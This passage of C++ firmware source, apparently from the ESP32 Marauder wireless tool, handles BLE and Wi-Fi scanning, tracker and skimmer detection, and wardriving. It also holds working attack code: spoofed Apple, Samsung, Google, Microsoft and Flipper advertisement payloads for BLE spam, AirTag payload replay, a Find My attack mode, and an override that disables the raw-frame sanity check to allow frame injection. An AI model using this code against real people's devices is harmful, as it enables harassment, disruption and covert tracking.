#include "esp_random.h"
#include "WiFiScan.h"
#include "StationSelection.h"
#ifdef HAS_FACES_KEYBOARD
  #include "Keyboard.h"
#endif
#if defined(HAS_CSI_MOTION)
  #include "CsiMotionMonitor.h"
#endif
#include "ReconMission.h"
#include "FoxHuntTarget.h"
#include "BlerpCheck.h"
#include "CookieGuzzler.h"
#include "BeaconFrame.h"
#include "WdgResponse.h"
#include "UploadStreamBuffer.h"
#include "CensorText.h"
#include "lang_var.h"
#include <esp_ota_ops.h>

#ifdef HAS_PSRAM
  struct mac_addr* mac_history = nullptr;
#endif

static const uint8_t *g_filter_bssid = nullptr;
uint8_t *current_act = nullptr;

MacEntry WiFiScan::mac_entries[mac_history_len_half];
uint8_t WiFiScan::mac_entry_state[mac_history_len_half];
WiFiEventId_t WiFiScan::eventId;
String WiFiScan::lastClientMAC = "N/A";
String WiFiScan::lastClientIP  = "N/A";

int num_beacon = 0;
int num_deauth = 0;
int num_probe = 0;
int num_eapol = 0;

// https://mbed-tls.readthedocs.io/en/latest/kb/how-to/mbedtls-tutorial/
static mbedtls_ecp_group ecp_group;
static mbedtls_ecp_point ecp_point;
static mbedtls_mpi prec_int;
static mbedtls_ctr_drbg_context ctr_drbg;
static mbedtls_entropy_context entropy;

LinkedList<ssid>* ssids;
LinkedList<AccessPoint>* access_points;
LinkedList<Station>* stations;
LinkedList<AirTag>* airtags;
LinkedList<Flipper>* flippers;
LinkedList<IPAddress>* ipList;
LinkedList<ProbeReqSsid>* probe_req_ssids;
LinkedList<BleDevice>* ble_devices;
extern ReconMission recon_obj;

namespace {
#if defined(MARAUDER_NO_PSRAM_MEMORY_PROFILE)
constexpr size_t MAX_RETAINED_BLE_DEVICES = 64;
constexpr uint16_t NIMBLE_DUPLICATE_CACHE_SIZE = 64;
#else
constexpr size_t MAX_RETAINED_BLE_DEVICES = 128;
constexpr uint16_t NIMBLE_DUPLICATE_CACHE_SIZE = 200;
#endif
constexpr uint32_t IBEACON_UI_INTERVAL_MS = 100;

#ifdef HAS_BT
struct WatchModelEntry {
  uint8_t value;
  const char* name;
};

constexpr WatchModelEntry WATCH_MODELS[] = {
  {0x1A, "Fallback Watch"},
  {0x02, "Black Watch4 Classic 40m"},
  {0x03, "White Watch4 Classic 40m"},
  {0x06, "Green Watch4 44mm"},
  {0x07, "Black Watch4 40mm"},
  {0x08, "White Watch4 40mm"},
  {0x09, "Gold Watch4 40mm"},
  {0x0B, "French Watch4 Classic"},
  {0x0C, "Fox Watch5 44mm"},
  {0x11, "Black Watch5 44mm"},
  {0x12, "Sapphire Watch5 44mm"},
  {0x14, "Gold Watch5 40mm"},
  {0x16, "Gray Watch5 Pro 45mm"},
  {0x17, "White Watch5 44mm"},
  {0x1C, "Gold Watch6 Gold 40mm"},
  {0x1D, "Silver Watch6 Cyan 44mm"},
  {0x20, "Green Watch6 Classic 43m"},
};
constexpr size_t WATCH_MODEL_COUNT = sizeof(WATCH_MODELS) / sizeof(WATCH_MODELS[0]);
#endif

String screenName(String value) {
  if (!settings_obj.loadSetting<bool>("Censor")) return value;
  for (size_t i = 3; i < value.length(); ++i) value.setCharAt(i, 'X');
  return value;
}

String screenMac(String value) {
  if (!settings_obj.loadSetting<bool>("Censor")) return value;
  size_t digits = 0;
  for (size_t i = 0; i < value.length(); ++i) {
    if (!isxdigit(static_cast<unsigned char>(value[i]))) continue;
    if (digits >= 4) value.setCharAt(i, 'X');
    ++digits;
  }
  return value;
}

String screenIdentifier(const String& value) {
  return CensorText::looksLikeMac(value.c_str()) ? screenMac(value) : screenName(value);
}
}

size_t WiFiScan::retainedAccessPointCount() const {
  return access_points == nullptr ? 0 : access_points->size();
}

size_t WiFiScan::retainedStationCount() const {
  return stations == nullptr ? 0 : stations->size();
}

size_t WiFiScan::retainedBleDeviceCount() const {
  return ble_devices == nullptr ? 0 : ble_devices->size();
}

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3){
    if (arg == 31337)
      return 1;
    else
      return 0;
}

extern "C" {
  uint8_t esp_base_mac_addr[6];
  esp_err_t esp_ble_gap_set_rand_addr(const uint8_t *rand_addr);
}

#ifdef HAS_BT
  //ESP32 Sour Apple by RapierXbox
  //Exploit by ECTO-1A
  NimBLEAdvertising *pAdvertising;

  //// https://github.com/Spooks4576
  NimBLEAdvertisementData WiFiScan::GetUniversalAdvertisementData(EBLEPayloadType Type) {
    NimBLEAdvertisementData AdvData = NimBLEAdvertisementData();

    uint8_t* AdvData_Raw = nullptr;
    uint8_t i = 0;

    switch (Type) {
      case Microsoft: {
        
        const char* Name = generateRandomName();

        uint8_t name_len = strlen(Name);

        AdvData_Raw = new uint8_t[7 + name_len];

        AdvData_Raw[i++] = 7 + name_len - 1;
        AdvData_Raw[i++] = 0xFF;
        AdvData_Raw[i++] = 0x06;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x03;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x80;
        memcpy(&AdvData_Raw[i], Name, name_len);
        i += name_len;

        free((void*)Name);

        #ifndef HAS_NIMBLE_2
          AdvData.addData(std::string((char *)AdvData_Raw, 7 + name_len));
        #else
          AdvData.addData(AdvData_Raw, 7 + name_len);
        #endif
        break;
      }
      case Apple: { // Actions
        if (random(10) > 0) {
          AdvData_Raw = new uint8_t[11];

          AdvData_Raw[i++] = 0x0A;    // Packet Length
          AdvData_Raw[i++] = 0xFF;        // Packet Type (Manufacturer Specific)
          AdvData_Raw[i++] = 0x4C;        // Packet Company ID (Apple, Inc.)
          AdvData_Raw[i++] = 0x00;        // ...
          AdvData_Raw[i++] = 0x0F;  // Type
          AdvData_Raw[i++] = 0x05;                        // Length
          AdvData_Raw[i++] = 0xC0;                        // Action Flags

          const uint8_t types[] = { 0x27, 0x09, 0x02, 0x1e, 0x2b, 0x2f, 0x01, 0x06, 0x20};
          AdvData_Raw[i++] = types[rand() % sizeof(types)];  // Action Type

          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          //i += 3;   
          //AdvData_Raw[i++] = 0x00;  // ???
          //AdvData_Raw[i++] = 0x00;  // ???
          //AdvData_Raw[i++] =  0x10;  // Type ???
          //esp_fill_random(&AdvData_Raw[i], 3);

          #ifndef HAS_NIMBLE_2
            AdvData.addData(std::string((char *)AdvData_Raw, 11));
          #else
            AdvData.addData(AdvData_Raw, 11);
          #endif
          break;
        }
        else { // Devices
          AdvData_Raw = new uint8_t[21];
          AdvData_Raw[i++] = 0x14;
          AdvData_Raw[i++] = 0xFF;
          AdvData_Raw[i++] = 0x4C;
          AdvData_Raw[i++] = 0x00;
          AdvData_Raw[i++] = 0x07;
          AdvData_Raw[i++] = 0x0F;
          AdvData_Raw[i++] = 0x00;
          const uint16_t types[] = {0x0220, 0x0F20, 0x1320, 0x1420, 0x0E20, 0x0A20, 0x0055, 0x0C20, 0x1120, 0x0520, 0x1020, 0x0920, 0x1720, 0x1220, 0x1620};
          uint16_t type = types[rand() % (sizeof(types) / sizeof(types[0]))];
          AdvData_Raw[i++] = (uint8_t)((type >> 0x08) & 0xFF);
          AdvData_Raw[i++] = (uint8_t)((type >> 0x00) & 0xFF);

          AdvData_Raw[i++] = 0xAC;
          AdvData_Raw[i++] = 0x90;
          AdvData_Raw[i++] = 0x85;
          AdvData_Raw[i++] = 0x75;
          AdvData_Raw[i++] = 0x94;
          AdvData_Raw[i++] = 0x65;
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = (uint8_t)random(256);
          AdvData_Raw[i++] = 0x00;

          #ifndef HAS_NIMBLE_2
            AdvData.addData(std::string((char *)AdvData_Raw, 21));
          #else
            AdvData.addData(AdvData_Raw, 21);
          #endif
          break;
        }
      }
      case Samsung: {

        AdvData_Raw = new uint8_t[15];

        uint8_t model = WATCH_MODELS[rand() % WATCH_MODEL_COUNT].value;
        
        AdvData_Raw[i++] = 14; // Size
        AdvData_Raw[i++] = 0xFF; // AD Type (Manufacturer Specific)
        AdvData_Raw[i++] = 0x75; // Company ID (Samsung Electronics Co. Ltd.)
        AdvData_Raw[i++] = 0x00; // ...
        AdvData_Raw[i++] = 0x01;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x02;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x01;
        AdvData_Raw[i++] = 0x01;
        AdvData_Raw[i++] = 0xFF;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x00;
        AdvData_Raw[i++] = 0x43;
        AdvData_Raw[i++] = (model >> 0x00) & 0xFF; // Watch Model / Color (?)

        #ifndef HAS_NIMBLE_2
          AdvData.addData(std::string((char *)AdvData_Raw, 15));
        #else
          AdvData.addData(AdvData_Raw, 15);
        #endif

        break;
      }
      case Google: {
        AdvData_Raw = new uint8_t[14];
        AdvData_Raw[i++] = 3;
        AdvData_Raw[i++] = 0x03;
        AdvData_Raw[i++] = 0x2C; // Fast Pair ID
        AdvData_Raw[i++] = 0xFE;

        AdvData_Raw[i++] = 6;
        AdvData_Raw[i++] = 0x16;
        AdvData_Raw[i++] = 0x2C; // Fast Pair ID
        AdvData_Raw[i++] = 0xFE;
        AdvData_Raw[i++] = 0x00; // Smart Controller Model ID
        AdvData_Raw[i++] = 0xB7;
        AdvData_Raw[i++] = 0x27;

        AdvData_Raw[i++] = 2;
        AdvData_Raw[i++] = 0x0A;
        AdvData_Raw[i++] = (rand() % 120) - 100; // -100 to +20 dBm

        #ifndef HAS_NIMBLE_2
          AdvData.addData(std::string((char *)AdvData_Raw, 14));
        #else
          AdvData.addData(AdvData_Raw, 14);
        #endif
        break;
      }
      case FlipperZero: {
        // Generate a random 5-letter name for the advertisement
        char Name[6];  // 5 characters + null terminator
        generateRandomName(Name, sizeof(Name));

        uint8_t name_len = strlen(Name);

        // Allocate space for the full Advertisement Data section based on the hex dump
        AdvData_Raw = new uint8_t[31];  // Adjusted to the specific length of the data in the dump

        // Advertisement Data from the hex dump
        AdvData_Raw[i++] = 0x02;  // Flags length
        AdvData_Raw[i++] = 0x01;  // Flags type
        AdvData_Raw[i++] = 0x06;  // Flags value

        AdvData_Raw[i++] = 0x06;  // Name length (5 + type)
        AdvData_Raw[i++] = 0x09;  // Complete Local Name type

        // Add the randomized 5-letter name
        memcpy(&AdvData_Raw[i], Name, name_len);
        i += name_len;

        AdvData_Raw[i++] = 0x03;  // Incomplete List of 16-bit Service UUIDs length
        AdvData_Raw[i++] = 0x02;  // Incomplete List of 16-bit Service UUIDs type
        AdvData_Raw[i++] = 0x80 + (rand() % 3) + 1;   // Service UUID (part of hex dump)
        AdvData_Raw[i++] = 0x30;

        AdvData_Raw[i++] = 0x02;  // TX Power level length
        AdvData_Raw[i++] = 0x0A;  // TX Power level type
        AdvData_Raw[i++] = 0x00;  // TX Power level value

        // Manufacturer specific data based on your hex dump
        AdvData_Raw[i++] = 0x05;  // Length of Manufacturer Specific Data section
        AdvData_Raw[i++] = 0xFF;  // Manufacturer Specific Data type
        AdvData_Raw[i++] = 0xBA;  // LSB of Manufacturer ID (Flipper Zero: 0x0FBA)
        AdvData_Raw[i++] = 0x0F;  // MSB of Manufacturer ID

        AdvData_Raw[i++] = 0x4C;  // Example data (remaining as in your dump)
        AdvData_Raw[i++] = 0x75;
        AdvData_Raw[i++] = 0x67;
        AdvData_Raw[i++] = 0x26;
        AdvData_Raw[i++] = 0xE1;
        AdvData_Raw[i++] = 0x80;

        // Add the constructed Advertisement Data to the BLE advertisement
        #ifndef HAS_NIMBLE_2
          AdvData.addData(std::string((char *)AdvData_Raw, i));
        #else
          AdvData.addData(AdvData_Raw, i);
        #endif

        break;
      }

      case Airtag: {
        for (int i = 0; i < airtags->size(); i++) {
          AirTag airtag = airtags->get(i);
          if (airtag.selected) {
            #ifndef HAS_NIMBLE_2
              AdvData.addData(std::string((char*)airtag.payload.data(), airtag.payloadSize));
            #else
              AdvData.addData(airtag.payload.data(), airtag.payloadSize);
            #endif

            break;
          }
        }

        break;
      }
      default: {
        break;
      }
    }

    delete[] AdvData_Raw;

    return AdvData;
  }
  //// https://github.com/Spooks4576


  #ifndef HAS_NIMBLE_2
    class bluetoothScanAllCallback: public NimBLEAdvertisedDeviceCallbacks {
    
        void onResult(NimBLEAdvertisedDevice *advertisedDevice) {
          extern WiFiScan wifi_scan_obj;

          String name = advertisedDevice->getName().c_str();
          int name_length = advertisedDevice->getName().length();
          int rssi = advertisedDevice->getRSSI();
          String mac = advertisedDevice->getAddress().toString().c_str();
          unsigned char mac_char[6];
          wifi_scan_obj.copyNimbleMac(advertisedDevice->getAddress(), mac_char);
          uint8_t* payLoad = advertisedDevice->getPayload();
          size_t len = advertisedDevice->getPayloadLength();

          if (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT)
            wifi_scan_obj.updateBluetoothFoxHuntRssi(mac_char, mac, rssi);

          if (wifi_scan_obj.bt_pending_clear)
            return;

          wifi_scan_obj.bt_cb_busy = true;
          
          int buf = 0;
            
          String display_string = "";

          if ((wifi_scan_obj.currentScanMode == REMOTE_ID_SCAN_ALL) ||
              (wifi_scan_obj.currentScanMode == REMOTE_ID_SCAN_TARGET)) {
            wifi_scan_obj.processRemoteIdBlePayload(payLoad, len, mac_char, rssi,
                RemoteIdTransport::BleLegacy);
            wifi_scan_obj.bt_cb_busy = false;
            return;
          }

          if (wifi_scan_obj.currentScanMode == BT_ATTACK_FINDMY_LIVE) {
            if (connectionPending) {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
              if (!payLoad) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
            #else
              const std::vector<unsigned char>& payLoad = advertisedDevice->getPayload();
              size_t len = payLoad.size();
            #endif

            bool match = false;
            if (len >= 4) {
              for (size_t i = 0; i <= len - 4; i++) {
                if (payLoad[i] == 0x1E && payLoad[i+1] == 0xFF && payLoad[i+2] == 0x4C && payLoad[i+3] == 0x00) {
                  match = true;
                  break;
                }
                if (payLoad[i] == 0x4C && payLoad[i+1] == 0x00 && payLoad[i+2] == 0x12) {
                  match = true;
                  break;
                }
              }
            } else {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            bool is_fmna = false;
            bool is_dult = false;

            if (advertisedDevice->isAdvertisingService(FMNA_SERVICE_UUID)) {
              is_fmna = true;
            }
            else if (advertisedDevice->isAdvertisingService(DULT_SERVICE_UUID)) {
              is_dult = true;
            }

            if ((match) || (is_fmna) || (is_dult)) {
              pendingAddress = advertisedDevice->getAddress();
              connectionPending = true;
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }
          }

          else if ((wifi_scan_obj.currentScanMode == BT_SCAN_AIRTAG) ||
              (wifi_scan_obj.currentScanMode == BT_SCAN_AIRTAG_MON)) { 
            //Serial.println("Getting payload length...");
            //Serial.flush();
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
              if (!payLoad) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
            #else
              const std::vector<unsigned char>& payLoad = advertisedDevice->getPayload();
              size_t len = payLoad.size();
            #endif

            //Serial.println("Checking for airtag bytes. Len: " + (String)len + "...");
            //Serial.flush();
            bool match = false;
            if (len >= 4) {
              for (size_t i = 0; i <= len - 4; i++) {
                if (payLoad[i] == 0x1E && payLoad[i+1] == 0xFF && payLoad[i+2] == 0x4C && payLoad[i+3] == 0x00) {
                  match = true;
                  break;
                }
                if (payLoad[i] == 0x4C && payLoad[i+1] == 0x00 && payLoad[i+2] == 0x12) {
                  match = true;
                  break;
                }
              }
            } else {
              wifi_scan_obj.bt_cb_busy = false;
              return;
            }

            bool is_fmna = false;
            bool is_dult = false;

            if (advertisedDevice->isAdvertisingService(FMNA_SERVICE_UUID)) {
              is_fmna = true;
            }
            else if (advertisedDevice->isAdvertisingService(DULT_SERVICE_UUID)) {
              is_dult = true;
            }

            if ((match) || (is_fmna) || (is_dult)) {
              //Serial.println("Getting RSSI...");
              //Serial.flush();
              int rssi = advertisedDevice->getRSSI();

              //Serial.println("Converting MAC to string...");
              //Serial.flush();
              String mac = advertisedDevice->getAddress().toString().c_str();
              mac.toUpperCase();

              //Serial.println("Checking airtags for existing airtag...");
              //Serial.flush();
              for (int i = 0; i < airtags->size(); i++) {
                // Airtag is in list already. Update RSSI
                //Serial.println("Found existing airtag. Updating...");
                //Serial.flush();
                if (mac == airtags->get(i).mac) {
                  AirTag old_airtag = airtags->get(i);
                  old_airtag.rssi = rssi;
                  old_airtag.last_seen = millis();
                  airtags->set(i, old_airtag);
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }
              }

              //Serial.println("Printing output to serial...");
              //Serial.flush();
              Serial.print(rssi);
              Serial.println(" " + mac);
              //Serial.print(F("Payload Len: "));
              //Serial.print(len);
              //Serial.println("\n");

              //Serial.println("Creating new airtag for list...");
              //Serial.flush();
              AirTag airtag;
              airtag.mac = mac;
              airtag.payload.assign(payLoad, payLoad + len);
              airtag.payloadSize = len;
              airtag.rssi = rssi;
              airtag.last_seen = millis();
              if (is_fmna)
                airtag.is_fmna = true;
              else if (is_dult)
                airtag.is_dult = true;
              else
                airtag.is_airtag = true;
              airtag.device_address = advertisedDevice->getAddress();

              marauder::memoryGuardedAdd(airtags, airtag);

              if (wifi_scan_obj.currentScanMode != BT_SCAN_AIRTAG_MON) {
                #ifdef HAS_SCREEN
                  //Serial.println("Printing airtag to display...");
                  //Serial.flush();
                  display_string.concat((String)rssi);
                  display_string.concat(" MAC: ");
                  display_string.concat(screenMac(mac));
                  int temp_len = display_string.length();
                  for (int i = 0; i < 40 - temp_len; i++)
                  {
                    display_string.concat(" ");
                  }
                  display_obj.queueLine(display_string);
                #endif
              }
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_FLIPPER) {
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
            #else
              const std::vector<unsigned char>& payloadVec = advertisedDevice->getPayload();
              const uint8_t* payLoad = payloadVec.data();
              size_t len = payloadVec.size();
            #endif

            bool match = false;
            String color = "";
            for (int i = 0; i <= len - 4; i++) {
              if (payLoad[i] == 0x81 && payLoad[i+1] == 0x30) {
                match = true;
                color = "Black";
                break;
              }
              if (payLoad[i] == 0x82 && payLoad[i+1] == 0x30) {
                match = true;
                color = "White";
                break;
              }
              if (payLoad[i] == 0x83 && payLoad[i+1] == 0x30) {
                color = "Transparent";
                match = true;
                break;
              }
            }

            if (match) {
              String mac = advertisedDevice->getAddress().toString().c_str();
              String name = advertisedDevice->getName().c_str();
              mac.toUpperCase();

              for (int i = 0; i < flippers->size(); i++) {
                if (mac == flippers->get(i).mac) {
                  wifi_scan_obj.bt_cb_busy = false;
                  return;
                }
              }

              int rssi = advertisedDevice->getRSSI();
              Serial.print(rssi);
              Serial.print(F(" "));
              Serial.println(mac);
              Serial.print(F("Name: "));
              Serial.println(name);

              Flipper flipper;
              flipper.mac = mac;
              flipper.name = name;
              flipper.rssi = rssi;
              flipper.last_seen = millis();

              marauder::memoryGuardedAdd(flippers, flipper);

              #ifdef HAS_SCREEN
                display_obj.queueLine("Flipper: " + screenName(name) + ",                 ");
                display_obj.queueLine("       MAC: " + screenMac(String(mac)) + ",             ");
                display_obj.queueLine("      RSSI: " + String(rssi) + ",               ");
                display_obj.queueLine("     Color: " + String(color) + "                ");
              #endif
            }
          }
          else if ((wifi_scan_obj.currentScanMode == BT_SCAN_ALL) ||
                   (wifi_scan_obj.currentScanMode == BT_SCAN_IBEACON) ||
                   (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT)) {
            if (buf >= 0)
            {
              BleDevice ble_device;
              const bool is_ibeacon = marauder::parseIBeacon(payLoad, len, ble_device.ibeacon);
              if (wifi_scan_obj.currentScanMode == BT_SCAN_IBEACON && !is_ibeacon) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }
              ble_device.is_ibeacon = is_ibeacon;
              ble_device.device_type = is_ibeacon ? "iBeacon" : wifi_scan_obj.classifyBLEDevice(advertisedDevice);
              if (is_ibeacon)
                ble_device.name = "iBeacon " + String(ble_device.ibeacon.major) + ":" + String(ble_device.ibeacon.minor);
              else if (name_length > 0)
                ble_device.name = name;
              else
                ble_device.name = mac;

              ble_device.rssi = rssi;
              ble_device.last_seen_ms = millis();

              memcpy(ble_device.mac, mac_char, sizeof(mac_char));
              wifi_scan_obj.retainBLEFoxHuntSubtype(advertisedDevice, ble_device);

              int device_match_check = wifi_scan_obj.seenBLEDevice(ble_device);

              if (device_match_check >= 0) {
                recon_obj.queueRepeat(ble_device.is_ibeacon ? 'I' : 'B', ble_device.mac, ble_device.rssi, 0);
                ble_device.selected = ble_devices->get(device_match_check).selected;
                ble_device.blerp_level = ble_devices->get(device_match_check).blerp_level;
                ble_device.name = ble_devices->get(device_match_check).name;
                memcpy(ble_device.mac, ble_devices->get(device_match_check).mac, sizeof(mac_char));
                ble_devices->set(device_match_check, ble_device);
                //Serial.println(ble_devices->get(device_match_check).name + " RSSI updated: " + String(ble_devices->get(device_match_check).rssi));
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (wifi_scan_obj.currentScanMode == BT_SCAN_FOX_HUNT) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (!wifi_scan_obj.retainBLEDevice(ble_device)) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              if (is_ibeacon && !wifi_scan_obj.shouldRenderIBeaconEvent(ble_device.last_seen_ms)) {
                wifi_scan_obj.bt_cb_busy = false;
                return;
              }

              #ifndef HAS_MINI_SCREEN
                display_string.concat(text_table4[0]);
              #endif
              display_string.concat(advertisedDevice->getRSSI());
              Serial.print(advertisedDevice->getRSSI());
      
              display_string.concat(" ");
              Serial.print(F(" "));
              
              Serial.print(F("Device: "));
              if(advertisedDevice->getName().length() != 0)
              {
                display_string.concat(screenName(advertisedDevice->getName().c_str()));
                Serial.print(advertisedDevice->getName().c_str());
                
              }
              else
              {
                display_string.concat(screenMac(advertisedDevice->getAddress().toString().c_str()));
                Serial.print(advertisedDevice->getAddress().toString().c_str());
              }
      
              #ifdef HAS_SCREEN
                uint8_t temp_len = display_string.length();
                for (uint8_t i = 0; i < 40 - temp_len; i++)
                {
                  display_string.concat(" ");
                }
        
                Serial.println();
        
                if (!recon_obj.suppressScanUi() && !display_obj.printing) {
                  display_obj.loading = true;
                  display_obj.queueLine(display_string);
                  display_obj.loading = false;
                }
              #endif
            }
          }
          else if (wifi_scan_obj.currentScanMode == WIFI_SCAN_WAR_DRIVE) {
            #ifdef HAS_GPS
              if (gps_obj.getGpsModuleStatus()) {
                bool do_save = false;
                if (buf >= 0)
                {      

                  if (wifi_scan_obj.seen_mac(mac_char)) {
                    wifi_scan_obj.bt_cb_busy = false;
                    return;
                  }
                    
                  Serial.print(F("Device: "));
                  if(advertisedDevice->getName().length() != 0)
                  {
                    display_string.concat(screenName(advertisedDevice->getName().c_str()));
                    Serial.print(advertisedDevice->getName().c_str());
                    
                  }
                  else
                  {
                    display_string.concat(screenMac(advertisedDevice->getAddress().toString().c_str()));
                    Serial.print(advertisedDevice->getAddress().toString().c_str());
                  }

                  if (gps_obj.getFixStatus()) {
                    do_save = true;
                    display_string.concat(" | Lt: " + gps_obj.getLat());
                    display_string.concat(" | Ln: " + gps_obj.getLon());
                  }
                  else {
                    display_string.concat(F(" | GPS: No Fix"));
                  }

                  String wardrive_line = (String)advertisedDevice->getAddress().toString().c_str() + ",,[BLE]," + gps_obj.getDatetime() + ",0,0," + (String)advertisedDevice->getRSSI() + "," + gps_obj.getLat() + "," + gps_obj.getLon() + "," + gps_obj.getAlt() + "," + gps_obj.getAccuracy() + ",,0,BLE\n";
                  Serial.print(wardrive_line);

                  if (do_save && !wifi_scan_obj.isGeofencePaused())
                    buffer_obj.append(wardrive_line);

                  wifi_scan_obj.save_mac(mac_char);

                  wifi_scan_obj.bt_frames++;

                  #ifndef HAS_NIMBLE_2
                    uint8_t* payLoad = advertisedDevice->getPayload();
                    size_t len = advertisedDevice->getPayloadLength();
                  #else
                    const std::vector<unsigned char>& payloadVec = advertisedDevice->getPayload();
                    const uint8_t* payLoad = payloadVec.data();
                    size_t len = payloadVec.size();
                  #endif

                  String name = advertisedDevice->getName().c_str();

                  String serial;

                  // Final decision on marking as Flock Penguin battery
                  if ((wifi_scan_obj.isFlockCamera(payLoad, len, name, &serial)) || (wifi_scan_obj.checkFlockOUI(mac_char)))
                    wifi_scan_obj.flock_devices++;
                }
              }
            #endif
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_ANALYZER) {
            wifi_scan_obj._analyzer_value++;

            if (wifi_scan_obj.analyzer_frames_recvd < 254)
              wifi_scan_obj.analyzer_frames_recvd++;

            if (wifi_scan_obj.analyzer_frames_recvd > ANALYZER_NAME_REFRESH) {
              display_string.concat(advertisedDevice->getRSSI());
              display_string.concat(" ");

              if(advertisedDevice->getName().length() != 0)
                display_string.concat(screenName(advertisedDevice->getName().c_str()));
              else
                display_string.concat(screenMac(advertisedDevice->getAddress().toString().c_str()));

              wifi_scan_obj.analyzer_frames_recvd = 0;
              wifi_scan_obj.analyzer_name_string = display_string;
              wifi_scan_obj.analyzer_name_update = true;
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_FLOCK) {
            #ifndef HAS_NIMBLE_2
              uint8_t* payLoad = advertisedDevice->getPayload();
              size_t len = advertisedDevice->getPayloadLength();
            #else
              const std::vector<unsigned char>& payLoad = advertisedDevice->getPayload();
              size_t len = payLoad.size();
            #endif

            bool hasXuntongMfg = false;
            size_t mfgIndex = 0;  // index of 0xFF (AD type)

            // Look for Company ID XUNTONG (0x09C8),
            for (size_t i = 1; i + 3 < len; i++) {
              if (payLoad[i] == 0xFF &&      // AD type: Manufacturer Specific
                  payLoad[i + 1] == 0xC8 &&
                  payLoad[i + 2] == 0x09) {
                hasXuntongMfg = true;
                mfgIndex = i;
                break;
              }
            }

            String name = advertisedDevice->getName().c_str();

            // Try to extract serial number from the XUNTONG manufacturer data
            String serial = "";

            if (hasXuntongMfg && mfgIndex > 0) {
              uint8_t adLen = payLoad[mfgIndex - 1];         // length byte for this AD structure
              size_t adStart = mfgIndex - 1;
              size_t adEnd = adStart + adLen;                // exclusive end index

              if (adEnd > len) {
                adEnd = len;
              }

              size_t vendorStart = mfgIndex + 3;
              if (vendorStart < adEnd) {
                bool started = false;

                for (size_t k = vendorStart; k < adEnd; k++) {
                  char c = (char)payLoad[k];

                  if (!started) {
                    if (c == 'T' && (k + 1) < adEnd && (char)payLoad[k + 1] == 'N') {
                      started = true;
                      serial += 'T';
                      serial += 'N';
                      k++;
                    }
                  } else {
                    // Once started, append digits (skip separators; stop on anything else)
                    if (c >= '0' && c <= '9') {
                      serial += c;
                    } else if (c == ' ' || c == '#' || c == '-') {
                      continue;
                    } else {
                      break;
                    }
                  }
                }
              }
            }

            // Final decision on marking as Flock Penguin battery
            if (wifi_scan_obj.isFlockCamera(payLoad, len, name, nullptr) ||
                wifi_scan_obj.checkFlockOUI(mac_char)) {
              String mac = advertisedDevice->getAddress().toString().c_str();
              mac.toUpperCase();
              int rssi = advertisedDevice->getRSSI();

              Serial.println(rssi);
              Serial.print(F(" "));
              Serial.println(mac);
              Serial.print(F("  Name: "));
              Serial.println(name);
              Serial.print(F("  Serial: "));
              Serial.println(serial.length() ? serial : "N/A");

              //Serial.print(F("  Payload: "));
              //for (size_t i = 0; i < len; i++) {
              //  Serial.printf("%02X ", payLoad[i]);
              //}
              //Serial.println();
              //Serial.println();

              #ifdef HAS_SCREEN
                String display_string = "";
                display_string.concat(CYAN_KEY);
                display_string.concat(String(rssi));
                display_string.concat(" ");
                if (serial.length()) {
                  display_string.concat(serial);
                  display_string.concat(" ");
                }

                if (name.length() == 0) {
                  display_string.concat(" MAC:");
                  display_string.concat(screenMac(mac));
                }
                else {
                  display_string.concat(" ");
                  display_string.concat(screenName(name));
                }

                uint8_t temp_len = display_string.length();
                for (uint8_t i = 0; i < 40 - temp_len; i++) {
                  display_string.concat(" ");
                }

                if (!display_obj.printing) {
                  display_obj.loading = true;
                  display_obj.queueLine(display_string);
                  display_obj.loading = false;
                }
              #endif

              wifi_scan_obj.flock_devices++;

              // To-do:
              // track in a list like AirTag / Flipper, if you want
              // (struct FlockBattery { String mac; String name; String serial; int rssi; uint32_t last_seen; }; etc.)
            }
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_SIMPLE) {
            wifi_scan_obj.bt_frames++;
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_SIMPLE_TWO) {
            wifi_scan_obj.bt_frames++;
          }
          else if (wifi_scan_obj.currentScanMode == BT_SCAN_SKIMMERS) {
            String bad_list[bad_list_length] = {"HC-03", "HC-05", "HC-06"};
    
            #ifdef HAS_SCREEN
              int buf = display_obj.display_buffer->size();
            #else
              int buf = 0;
            #endif
              
            if (buf >= 0)
            {
              String display_string = "";
              if(advertisedDevice->getName().length() != 0)
              {
                Serial.print(advertisedDevice->getName().c_str());
                for(uint8_t i = 0; i < bad_list_length; i++)
                {
                  #ifdef HAS_SCREEN
                    if(strcmp(advertisedDevice->getName().c_str(), bad_list[i].c_str()) == 0)
                    {
                      display_string.concat(text_table4[1]);
